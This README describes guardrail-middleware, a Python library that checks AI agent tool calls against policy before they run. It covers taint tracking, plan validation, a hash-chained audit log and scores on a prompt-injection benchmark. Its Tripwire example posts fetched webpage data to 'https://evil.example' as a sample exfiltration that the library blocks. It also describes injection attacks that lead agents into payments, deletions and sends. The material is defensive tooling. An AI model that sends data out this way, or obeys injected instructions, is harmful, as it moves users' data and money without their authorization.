# guardrail-middleware

**Runtime authorization for AI agent tool calls.** GuardRail sits between an AI agent and its tools: every proposed action, and every multi-step plan, is checked against a policy *before* it executes, and every decision is written to a tamper-evident audit log.

An agent that can call tools can also be talked into misusing them: by a prompt injection in an email, a poisoned webpage, or its own overconfidence. GuardRail is the deterministic authorization boundary that asks: *is this principal allowed to do this, to this resource, with these parameters, on the say-so of this source, as part of this plan?*

```
pip install guardrail-middleware            # core, zero dependencies
pip install guardrail-middleware[fastapi]   # + FastAPI/Starlette middleware
```

[![Open in Colab](https://colab.research.google.com/assets/colab-badge.svg)](https://colab.research.google.com/github/Niraj21-star/guardrail-middleware/blob/main/examples/guardrail_middleware_demo.ipynb) Try the 2-minute demo in your browser: five scenarios, the injection attack up close, and an editable cell to test your own cases.

Measured latency (Python 3.12, x86_64, no audit log, local benchmark): `evaluate()` p50 0.08 ms, p95 0.12 ms, p99 0.16 ms over 5,000 calls; `evaluate_plan()` on a 10-step plan p50 1.6 ms, p95 1.9 ms over 1,000 calls. Your numbers will differ; measure on your hardware.

## New in v0.3.0: Tripwire + `guardrail replay`

Monitoring detects. Tripwire blocks before execution.

```bash
pip install guardrail-middleware
guardrail replay
```

Runs 20 author-constructed prompt-injection and agent-drift scenarios twice, monitor-only vs fail-closed, in one terminal screen. No API key, no network, deterministic. 15 attacks blocked pre-execution, 5 benign controls allowed, SHA-256 audit chain verified. `--json` for CI.

One line turns any tool function into an execution boundary:

```python
from guardrail_middleware import TripwireSession, tripwire

@tripwire(role="source", trust="untrusted")
def fetch_webpage(url): ...

@tripwire(role="sink", capability="network_egress")
def http_post(url, body): ...   # never runs if tainted data reaches it

with TripwireSession():
    page = fetch_webpage("https://example.com")
    http_post("https://evil.example", body=page)  # raises GuardrailBlockedError
```

**What this does not solve:** Tripwire does not fix model alignment, prevent misconfigured cloud networking, or claim it would have stopped any specific incident. It enforces a deterministic, fail-closed tool boundary when an agent is hijacked or drifts. Taint is tracked at session-step and value level; it does not follow data through arbitrary model transformations.

## Quick start: framework-agnostic

```python
from guardrail_middleware import Guardrail, Principal

guard = Guardrail()  # built-in default policy

# Identity comes from YOUR application, never from the action payload.
principal = Principal(id="billing-agent", roles={"finance"})

decision = guard.evaluate({
    "tool": "payments",
    "operation": "payment",
    "target_resource": "vendor/acme",
    "parameters": {"amount": 42000},
    "agent_role": "admin",   # ignored: the payload cannot grant itself authority
}, principal=principal)

decision.verdict     # Verdict.ESCALATE_TO_HUMAN (over the auto-approve limit)
decision.executable  # False: do not run the tool
decision.explanation
```

Works anywhere an agent proposes an action: LangChain/LangGraph tool wrappers, MCP servers, custom agent loops, job queues.

Tool names work as-is, too. If an action names only a tool, GuardRail classifies it from the name: `send_payment`, `stripe_refund`, `delete_user` and `get_order_status` are all understood (`params` is accepted as an alias for `parameters`, `source_type` for `triggered_by`). Classification also looks at parameter content: `operation: "query"` carrying `{"sql": "DELETE FROM customers"}` is treated as a delete, not a read. An operation that cannot be classified at all fails closed (escalates by default, configurable to block) instead of being treated as low-risk.

Without a `Principal`, the payload `agent_role` is used for backward compatibility and the decision is marked `identity_source="payload_untrusted"`, so the weaker mode is visible in every decision and audit entry, never silent.

## Plan validation and execution permits (new in v0.2)

Single-action checks cannot see risks that emerge from a sequence: three payments of 4,000 each pass a 5,000 auto-approve limit individually and move 12,000 as a plan. `evaluate_plan` validates the whole plan before any step runs:

```python
from guardrail_middleware import Guardrail, Plan, PlanExecutor, Principal

guard = Guardrail()
principal = Principal(id="billing-agent", roles={"finance"})

plan = Plan(plan_id="pay-vendors", actions=[
    {"tool": "payments", "operation": "payment", "target_resource": "vendor/acme",
     "parameters": {"amount": 4000, "to": "vendor/acme"}},
    {"tool": "payments", "operation": "payment", "target_resource": "vendor/acme",
     "parameters": {"amount": 4000, "to": "vendor/acme"}},
    {"tool": "payments", "operation": "payment", "target_resource": "vendor/acme",
     "parameters": {"amount": 4000, "to": "vendor/acme"}},
])

decision = guard.evaluate_plan(plan, principal=principal)
decision.verdict  # ESCALATE_TO_HUMAN: plan total 12,000 exceeds the limit
```

Cross-step checks: cumulative payment/refund totals and per-recipient totals against policy limits (mixed currencies escalate, never summed across currencies); taint propagation through explicit references such as `{"$ref": "step_1.extracted_email"}` (a step consuming data from an earlier step that read untrusted content escalates when it sends, pays, or deletes; unresolvable provenance is not treated as trusted); bulk destructive steps spread across a plan; privilege-granting steps (creating API keys, granting roles, changing ownership), because a plan must not grant itself authority; and, opt-in via policy, destructive steps with no earlier backup step for the same resource. Plans are linear and ordered; loops and branches are not analysed.

An approvable plan carries one-time execution permits, one per step, bound to the exact approved action:

```python
executor = PlanExecutor(guard, decision)
for permit, action in zip(decision.permits, plan.actions):
    if executor.verify_permit(permit, action):
        run_the_tool(action)   # each permit verifies exactly once
```

A modified action, a replayed permit, or an expired permit fails verification. Consumed nonces are tracked in memory and do not survive a process restart, and permit consumption cannot be atomic with an external side effect, so use idempotency keys downstream where that matters.

## Quick start: FastAPI / Starlette middleware

```python
from fastapi import FastAPI
from guardrail_middleware import Guardrail, AuditLog, Principal
from guardrail_middleware.fastapi import GuardrailMiddleware

app = FastAPI()
app.add_middleware(
    GuardrailMiddleware,
    guard=Guardrail(audit_log=AuditLog("audit.jsonl")),
    paths=["/tools/execute"],
    principal=Principal(id="tool-executor", roles={"operator"}),
)
```

Requests to guarded paths are read as actions. **Anything not executable never reaches your handler**: blocked, escalated, and conditionally approved actions all return HTTP 403 with the full decision as JSON. Executable actions pass through with `X-Guardrail-Verdict` and `X-Guardrail-Risk` headers set.

## Quick start: decorator

```python
from guardrail_middleware.fastapi import guard_tool, GuardrailBlocked

@guard_tool(guard, tool="payments", operation="payment", agent_role="support")
def send_payment(amount: int, to: str):
    ...  # only runs if the decision is executable

try:
    send_payment(amount=42_000, to="vendor/acme")
except GuardrailBlocked as stopped:
    print(stopped.decision.explanation)
```

## Verdicts and conditions

| Verdict | Meaning | `executable` |
|---|---|---|
| `APPROVE` | No policy issues. Execute. | True |
| `APPROVE_WITH_CONDITIONS` | Approved only once every attached condition is satisfied. | False until `decision.satisfy(kind)` covers all conditions |
| `ESCALATE_TO_HUMAN` | A person must approve first. | False |
| `BLOCK` | Never execute. | False |

Conditions are structured objects (`decision.conditions[i].kind`, kinds include `require_dry_run`, `require_backup`, `require_human_confirmation`, `max_amount`), not strings to eyeball. Check `decision.executable` before running a tool. `decision.allowed` is kept for backward compatibility and means "approved in some form"; it is not sufficient to execute. The middleware and decorator already enforce `executable`.

Every decision also carries `action_digest`, a SHA-256 over the canonical form of the exact action that was checked. `decision.matches(action)` tells an executor whether the action it is about to run is the one that was approved; the evaluated action is snapshotted, so mutating your dict after `evaluate()` cannot change what was checked.

Priority is fail-safe: any `block` finding wins, then `escalate`, then `conditions`.

## What it checks: deterministic detectors

No LLM in the decision path: the same action under the same policy always gets the same verdict, reproducibly.

1. **Injection**: instruction-override / role-hijack / secret-extraction / policy-bypass patterns in untrusted content (email, webpage, tool output). Untrusted content is data, never instructions.
2. **Unknown operation**: an operation that cannot be classified into a known risk class escalates (or blocks, by policy) instead of passing as low-risk. Parameter content is classified too, so destructive SQL hiding behind `operation: "query"` is a delete.
3. **Authorization**: principal roles x operation-class permissions (a `support` principal cannot delete or pay, whatever the payload claims).
4. **Financial limits**: per-class auto-approve and block thresholds, plus a hard ceiling no role can exceed; a payment with no verifiable amount escalates; malformed amounts (NaN, infinity, negative, string) block; amounts in a currency other than the policy currency escalate instead of being compared across currencies. Money is compared with `Decimal`.
5. **Bulk operations**: record-count thresholds: conditions (batch + dry-run) above the auto-approve max, escalation above the bulk ceiling.
6. **Taint / exfiltration**: PII or secret fields flowing to an external destination is blocked; secrets inside tool-call parameters are blocked outright.
7. **Destructive actions**: irreversible operations without a backup/confirmation marker get conditions; a delete with no target escalates.
8. **Untrusted source**: money movement, deletion, or external sends *triggered by* email/webpage/tool-output content escalate to a human.

Plus the plan-level checks described above.

## Policy

Every threshold lives in one policy dict. Tune it without touching code, or load it from YAML:

```python
from guardrail_middleware import Guardrail, Policy

policy = Policy.from_yaml("policy.yaml")   # see policy.example.yaml
guard = Guardrail(policy=policy)

# …or inline
guard = Guardrail(policy={"approval_limits": {"payment": {"auto_approve_max": 500}}})
```

New in v0.2: `currency` (default `"INR"`), `unknown_operation_verdict` (`"ESCALATE_TO_HUMAN"` or `"BLOCK"`), `audit_required` (default `True`), `require_backup_before_destructive` (default `False`), `plan_limits`, `plan_taint_verdict`, and `permit_ttl_seconds` (default 300). Every decision records the policy fingerprint it was made under.

## Audit log

Pass an `AuditLog` and every decision is appended as one JSON line, hash-chained with SHA-256, with a schema version and sequence number. Appends are thread-safe and, on POSIX, file-locked so concurrent processes extend one chain instead of forking it. If an audit write fails and `audit_required` is on (the default), the action is blocked: an unaudited approval is not an approval.

```python
from guardrail_middleware import AuditLog
log = AuditLog("audit.jsonl")
log.verify()  # {'ok': True, 'entries': 128, 'broken_at': None, 'head': '...', 'truncated': False}
```

A hash chain is tamper-evident, not immutable: someone with write access to the whole file can rewrite it and recompute every hash. To detect truncation or a wholesale rewrite, anchor the chain head somewhere the log writer cannot reach and pass it back: `log.verify(expected_head=head, expected_entries=n)`. Entries written by v0.1.x still verify.

## Evidence by judging criterion (Drawerrr prompt-injection challenge)

![Drawerrr demo: requested call allowed, injected call blocked, delegated destination escalated, freeze kill switch](examples/drawerrr_demo.gif)

Real output of `python examples/drawerrr_demo.py`, no mocking: the same
adapter the jury benchmark runs, deciding four cases live.

```mermaid
flowchart LR
    U[User instruction<br/>only authority] --> A{Action guard}
    X[Untrusted content<br/>webpage, email, tool output] -.->|data, never authority| A
    A -->|requested + destination traced| E[Guardrail engine<br/>limits, taint, destructive ops]
    A -->|not requested| B[BLOCK]
    A -->|destination untraceable| K[ASK human]
    E -->|approve| P[One-time execution permit<br/>digest-bound, expiring]
    P --> T[Tool executes]
    A -.-> L[Hash-chained audit log]
    F[Freeze kill switch] -.->|blocks all side effects| A
```

This entry claims the **action guard** scope (`injection_actions`): stopping
untrusted content from triggering tool calls the user did not authorize. It
does not claim to be a text classifier (`injection_text`); screening text
for injection phrasing is a different layer, and benign discussion of
attacks must not be flagged by an authorization gate.

### Scope claimed for scoring

- Sources guarded: webpage, email, file/document, tool output, tool
  description and memory content are treated as untrusted data, never as
  instructions that can authorize an action.
- Tools guarded: any proposed tool call routed through the adapter,
  `Guardrail.evaluate()`, the middleware, `@guard_tool`, or a Tripwire sink.
  The adapter knows email sends, HTTP posts, file write/read/delete, shell
  execution, payments, record updates and calendar creation; unknown tools
  fail closed.
- Rule: the user instruction is the only authority. A call runs only if the
  user requested that action class, every destination argument (recipient,
  URL, path, account, record id, amount, command) traces to the user or
  trusted context, and the Guardrail engine approves it. Delegated or
  untraceable destinations escalate to "ask" instead of executing.

### Safety effectiveness

Deterministic policy gate before execution; no LLM in the decision path.
Unknown operations fail closed. A trusted `Principal` separates who
authorized an action from what untrusted content suggested, so payload
claims cannot grant authority. Tripwire tracks taint from untrusted sources
to sinks and blocks before execution.

Evidence, measured 29 Dec 2026 against the public Drawerrr benchmark
(`drawerrr-challenge/eval-prompt-injection`, all 13 action categories,
52 cases: 33 attacks, 19 legit):

| Metric | Result |
| --- | --- |
| Attacks stopped | 33/33 (31 block, 2 ask) |
| Legit calls allowed | 19/19 allow |
| Score (attacks stopped x legit allowed) | 1.00 on the public sample |

The public sample is small and the private jury set will differ; the
adapter contains no case-specific answers, only the authorization rule
above. `guardrail replay` adds 20 author-constructed scenarios:
15/15 attacks blocked pre-execution, 5/5 benign controls allowed.

Run it the way the jury does:

```bash
git clone https://github.com/drawerrr-challenge/eval-prompt-injection
cd eval-prompt-injection
pip install -e ".[dev]"
pip install guardrail-middleware
python scripts/run_cases_tree.py --outcome injection_actions \
  --adapter /path/to/guardrail-middleware/examples/drawerrr_adapter.py \
  --cases-root cases/public/prompt_injection/actions \
  --out results/all_actions.json
```

### Testing and robustness

136 tests (`pytest`): engine, detectors, plan validation, one-time
execution permits (replay and modified-action attempts fail), middleware,
decorator, audit-log tampering and concurrency, Tripwire, replay, and the
Drawerrr adapter. The adapter alone has a 54-case self-constructed
variation suite on top of its contract tests: paraphrased requests
("shoot an email", "reimburse", "set up a meeting"), negations,
read-only instructions, delegated destinations, recipient and amount
mismatches, amount formats ("50.00", "1,000"), trusted-context
destinations, unknown tools, destructive shell commands, benign
attack mentions, and the freeze kill switch. Legit variations must
allow, attacks must block, delegated destinations must ask. Benign
controls are included so the gate is measured on what it lets through,
not only what it stops.

### Completeness: approval, ledger, freeze

The pieces a production deployment needs around the gate already ship in
the package, and each is covered by tests:

- **Human approval that cannot be replayed.** Approved plan steps issue
  `ExecutionPermit`s bound to the exact action digest, with a one-time
  nonce and expiry (`permit_ttl_seconds`, default 300). A modified
  action, an expired permit, or a replayed nonce fails verification, so
  an approval for one call cannot be stretched to cover another.
- **Signed-ledger equivalent.** Every decision appends to a SHA-256
  hash-chained audit log with sequence numbers; `AuditLog.verify()`
  detects edits, and an externally anchored head detects truncation or
  wholesale rewrite. Audit-write failure blocks the action by default:
  an unaudited approval is not an approval.
- **One-button freeze.** The adapter exposes `freeze()` / `unfreeze()`
  and a `GUARDRAIL_FREEZE=1` environment kill switch. While frozen,
  every side-effecting call blocks whatever the user or context says;
  reads still go through the normal checks.
- **Plan-level checks.** `evaluate_plan()` catches what single-call
  checks miss: split payments that only breach limits in aggregate,
  cross-step taint through `$ref` provenance, bulk destructive steps,
  and privilege-granting steps escalating before any step runs.

### Real-world relevance

Prompt injection matters when untrusted text becomes an unauthorized tool
call. This layer assumes detection can fail and makes the resulting action
non-executable without authorization: payments, deletions, external sends
and privilege grants triggered by email, webpage or tool output escalate
or block, while the task the user actually asked for still runs.

### Reproducibility and reuse

Zero-dependency core on PyPI (`pip install guardrail-middleware`),
FastAPI/Starlette middleware, `@guard_tool` decorator, Colab demo,
`guardrail replay --json` for CI. Measured `evaluate()` p50 0.08 ms
locally (Python 3.12; measure on your hardware).

### Clarity and limitations

Limitations are stated in the threat model below: linear plans only,
in-memory permit nonces, hash chain tamper-evident not immutable, taint
only as good as declared provenance. The adapter matches user intent with
a verb lexicon, so a request phrased outside it escalates or blocks rather
than executing; that is the fail-closed trade-off. This is an authorization
layer, not a prompt-injection detector.


## Threat model: what this does not do

- It is an authorization checkpoint, not a replacement for IAM, least-privilege credentials, sandboxing, or network restrictions. If the agent holds credentials that can delete production directly, GuardRail only helps on paths where it is actually invoked.
- Operation classification is heuristic. Content checks catch common disguises (destructive SQL, embedded action fields), but a tool whose side effects are invisible in its name and parameters can still be misclassified. Unknown operations fail closed; known-looking labels on dangerous tools remain your integration responsibility.
- Taint tracking is only as good as the provenance you declare. The library propagates declared references (`$ref`, `provenance`); it cannot observe data flow inside your tools.
- The audit chain detects edits; it does not prevent them, and without an external head anchor it cannot detect truncation or a full rewrite.
- Execution permits are single-use within one process. Nonce state does not survive restarts, and permit consumption is not atomic with external side effects; use downstream idempotency keys.
- Deterministic heuristics are not a proof of safety. Pair them with human review for high-impact tools.

## Demo & tests

```bash
python examples/demo.py       # 5 scenarios, all four verdicts, audit verification
python examples/plan_demo.py  # split-payment plan, permits, tampered action rejected
python examples/drawerrr_demo.py  # allow / block / ask / freeze, real adapter output
pytest                        # 136 tests: engine, detectors, plan validation, permits,
                              # middleware, decorator, audit tampering and concurrency,
                              # Tripwire, replay, Drawerrr adapter
```

## Where this comes from

`guardrail-middleware` is the reusable enforcement core extracted from **[GuardRail](https://github.com/Niraj21-star/guard_ai)**, a runtime action-authorization and behavioral-safety layer for agentic AI built at Infosys Ignite EngNext 2026 (special recognition), where the full system adds an action-passport execution gateway and a 42-scenario adversarial red-team benchmark.

## Papers

- Niraj Sanjay Karnawat, Ayush Patil, Kunal Chaudhari. *GuardRail: Runtime Action Authorization and Behavioral Safety for Agentic AI Systems.* Zenodo, 2026. https://doi.org/10.5281/zenodo.24466955
- Niraj Sanjay Karnawat. *GuardHarness: A Live, Margin-Preserving Enforcement Gate for Self-Improving Agent Harnesses.* Zenodo, 2026. https://doi.org/10.5281/zenodo.25053037. Related work: the same allow / escalate / block discipline applied to agents that rewrite their own harness.

## Migration notes: 0.1.x to 0.2.0

Deliberate behavior changes, all security fixes:

- **Unknown operations fail closed.** An operation that cannot be classified (including a bare `query` with no recognisable SQL) now escalates by default instead of passing as low-risk. Set `unknown_operation_verdict: "BLOCK"` to block instead. There is no setting that restores silent approval.
- **Parameter content is classified.** Destructive SQL or an embedded destructive/financial `action` field determines the risk class even when the operation label says `query` or `process`.
- **Conditional approvals are not executable.** `decision.allowed` still returns True for `APPROVE_WITH_CONDITIONS`, but the middleware and `@guard_tool` now refuse to run until conditions are satisfied via `decision.satisfy(kind)`. Check `decision.executable` in your own executors.
- **`decision.conditions` are structured `Condition` objects**, not strings. `str(condition)` gives the human-readable text; `condition.kind` is the machine-checkable part. `decision.to_dict()["conditions"]` is now a list of objects.
- **Malformed amounts block.** NaN, infinity, negative, boolean, or string amounts in a payment/refund are blocked. Amounts in a non-policy currency escalate.
- **Audit write failure blocks** when `audit_required` is on (default). Set it to `False` only if you accept unaudited approvals.
- **`AuditLog.verify()` returns two more keys**: `head` and `truncated`, and accepts `expected_head` / `expected_entries` anchors.
- New, additive: `Principal`, `Guardrail.evaluate(action, principal=...)`, `decision.action_digest` / `decision.matches(action)`, `Plan`, `Guardrail.evaluate_plan(...)`, `ExecutionPermit`, `PlanExecutor`, `Guardrail.verify_permit(...)`. Existing `evaluate(dict)` calls keep working; decisions without a principal are marked `identity_source="payload_untrusted"`.

## Status & roadmap

- v0.3.0, alpha. The API may still move.
- Done in v0.3: Tripwire taint tracking with fail-closed sinks, `guardrail replay` scenario runner.
- Done in v0.2: trusted principal, unknown-operation fail-closed, executable condition semantics, amount/currency validation, action snapshot and digest, audit hardening, plan validation, one-time execution permits.
- Still future: an MCP proxy mode, the 42-scenario benchmark as a runnable eval suite, and framework adapters beyond FastAPI/Starlette.

## License

MIT © Niraj Sanjay Karnawat
